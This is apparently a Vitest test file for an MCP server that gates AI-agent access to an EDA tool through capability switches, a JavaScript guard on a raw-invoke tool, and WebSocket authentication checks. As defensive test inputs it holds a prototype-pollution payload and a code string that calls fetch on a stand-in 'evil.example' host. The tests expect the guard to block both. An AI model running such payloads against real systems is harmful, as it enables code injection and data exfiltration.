import { WebSocket } from "ws";
import { describe, expect, it } from "vitest";
import {
  CAPABILITY_IDS,
  CAPABILITY_REGISTRY,
  evaluateSurface,
  listAllCatalogMethods,
  lookupEdaMethodCapability,
  resolveCapabilities,
} from "@jlceda-typed-mcp/core";
import { AuditLogger } from "../src/audit.js";
import { CliAdapter, type McpToolCaller } from "../src/adapters/cli-adapter.js";
import { ExtAdapter, WsExtBridgeServer } from "../src/adapters/ext-adapter.js";
import { ALL_TOOLS, executeToolDef, getEnabledTools } from "../src/tools/index.js";

describe("Deep policy isolation across all 28 switches", () => {
  it("isolates every single capability switch independently in strict+1 mode", () => {
    for (const capId of CAPABILITY_IDS) {
      const cliState = resolveCapabilities("strict", { [capId]: true }, "cli");
      const enabledTools = getEnabledTools(cliState);
      for (const tool of enabledTools) {
        expect(tool.capability, `Only ${capId} tools should be enabled`).toBe(capId);
      }

      const extState = resolveCapabilities("strict", { [capId]: true }, "ext");
      if (CAPABILITY_REGISTRY[capId].cliScope === "cli-only") {
        expect(extState.flags[capId]).toBe(false);
        expect(getEnabledTools(extState)).toEqual([]);
      }
    }
  });

  it("ensures every single 4.1.148 method is denied under strict and only allowed under its exact owner", () => {
    const strict = resolveCapabilities("strict");
    for (const { namespace, method } of listAllCatalogMethods()) {
      const owner = lookupEdaMethodCapability(namespace, method);
      expect(owner).not.toBeNull();
      expect(evaluateSurface(strict, { kind: "eda_method", namespace, method })).toMatchObject({
        allowed: false,
        reason: "capability_disabled",
        capability: owner,
      });

      const ownerState = resolveCapabilities("strict", { [owner!]: true }, "cli");
      expect(evaluateSurface(ownerState, { kind: "eda_method", namespace, method })).toMatchObject({
        allowed: true,
        capability: owner,
      });
    }
  });

  it("rejects prototype keys and raw_invoke without explicit acknowledgement or passing js-guard", async () => {
    for (const protoKey of ["__proto__", "constructor", "prototype", "toString", "valueOf", "hasOwnProperty"]) {
      const strict = resolveCapabilities("standard");
      expect(evaluateSurface(strict, { kind: "eda_method", namespace: protoKey, method: "get" })).toMatchObject({
        allowed: false,
        reason: "unknown_surface",
        recordUnknownHit: true,
      });
    }

    let upstreamTouched = false;
    const fakeCaller: McpToolCaller = {
      async callTool(_name, args) {
        if (args.path === "session.list") {
          return {
            content: [{ type: "text", text: JSON.stringify({ ok: true, data: [{ sessionId: "u1", renderId: 1, origin: "user" }] }) }],
          };
        }
        upstreamTouched = true;
        return { content: [{ type: "text", text: JSON.stringify({ ok: true, data: 42 }) }] };
      },
      async close() {},
    };

    const caps = resolveCapabilities("review", { "escape.raw_invoke": true }, "cli");
    const audit = new AuditLogger();
    const adapter = new CliAdapter({ capabilities: caps, audit, caller: fakeCaller });
    const rawTool = ALL_TOOLS.find((t) => t.name === "eda_raw_invoke")!;
    const ctx = { capabilities: caps, adapter, audit, allowedHostDirs: [] };

    // Prototype key rejected inside tool params/properties too
    const stdCaps = resolveCapabilities("standard");
    const stdAdapter = new CliAdapter({ capabilities: stdCaps, audit, caller: fakeCaller });
    const schEdit = ALL_TOOLS.find((t) => t.name === "eda_sch_edit")!;
    const protoProp = await executeToolDef(
      schEdit,
      {
        session: "u1",
        action: "modify",
        kind: "wire",
        primitiveId: "w1",
        properties: JSON.parse('{"__proto__":{"polluted":true}}'),
      },
      { capabilities: stdCaps, adapter: stdAdapter, audit, allowedHostDirs: [] },
    );
    expect(protoProp.isError).toBe(true);
    expect(protoProp.content[0]!.text).toContain("invalid_input");

    // Missing acknowledgeNotASandbox=true
    const noAck = await executeToolDef(rawTool, { session: "u1", code: "return 1;", acknowledgeNotASandbox: false }, ctx);
    expect(noAck.isError).toBe(true);

    // Blocked by js-guard
    const badJs = await executeToolDef(
      rawTool,
      { session: "u1", code: `return await fetch("https://evil.example");`, acknowledgeNotASandbox: true },
      ctx,
    );
    expect(badJs.isError).toBe(true);
    expect(badJs.content[0]!.text).toContain("js-guard");
    expect(upstreamTouched).toBe(false);

    // Allowed benign call reaches mock upstream
    const okJs = await executeToolDef(rawTool, { session: "u1", code: "return 40 + 2;", acknowledgeNotASandbox: true }, ctx);
    expect(okJs.isError).toBeUndefined();
    expect(upstreamTouched).toBe(true);
  });

  it("handles malformed WS frames, auth timeout (4401), replacement (4000), and concurrent invocations", async () => {
    const token = "ws-deep-test-token";
    const bridge = await WsExtBridgeServer.start({ host: "127.0.0.1", port: 0, token, authTimeoutMs: 500 });
    const adapter = new ExtAdapter({
      capabilities: resolveCapabilities("review", {}, "ext"),
      audit: new AuditLogger(),
      transport: bridge,
      requestTimeoutMs: 2_000,
    });

    try {
      // 1. Auth timeout closes idle unauthenticated socket with 4401
      const idleWs = new WebSocket(bridge.url);
      const idleCode = await new Promise<number>((resolve) => idleWs.once("close", resolve));
      expect(idleCode).toBe(4401);

      // 2. Non-JSON frame closes socket with 4400
      const junkWs = new WebSocket(bridge.url);
      const junkCode = await new Promise<number>((resolve) => {
        junkWs.once("open", () => junkWs.send("{not-json"));
        junkWs.once("close", resolve);
      });
      expect(junkCode).toBe(4400);

      // 3. Replacement connection closes first socket with 4000
      const ws1 = new WebSocket(bridge.url);
      const ws1Replaced = new Promise<number>((resolve) => ws1.once("close", resolve));
      await new Promise<void>((resolve) => {
        ws1.once("open", () => ws1.send(JSON.stringify({ type: "auth", token })));
        ws1.on("message", (raw) => {
          if (JSON.parse(String(raw)).type === "auth_ok") resolve();
        });
      });

      const ws2 = new WebSocket(bridge.url);
      await new Promise<void>((resolve) => {
        ws2.once("open", () => ws2.send(JSON.stringify({ type: "auth", token })));
        ws2.on("message", (raw) => {
          const msg = JSON.parse(String(raw)) as Record<string, unknown>;
          if (msg.type === "auth_ok") {
            resolve();
            return;
          }
          if (msg.type === "invoke") {
            const delay = msg.method === "getAllBoardsInfo" ? 40 : 5;
            setTimeout(() => {
              ws2.send(JSON.stringify({ type: "result", id: msg.id, ok: true, data: msg.method }));
            }, delay);
          }
        });
      });

      expect(await ws1Replaced).toBe(4000);

      // 4. Out-of-order concurrent invocations resolve to their matching callers
      const [r1, r2] = await Promise.all([
        adapter.invokeEda("dmt_Board", "getAllBoardsInfo", { params: [] }),
        adapter.invokeEda("dmt_Pcb", "getAllPcbsInfo", { params: [] }),
      ]);
      expect(r1).toEqual({ ok: true, data: "getAllBoardsInfo" });
      expect(r2).toEqual({ ok: true, data: "getAllPcbsInfo" });
    } finally {
      await adapter.close();
    }
  });
});
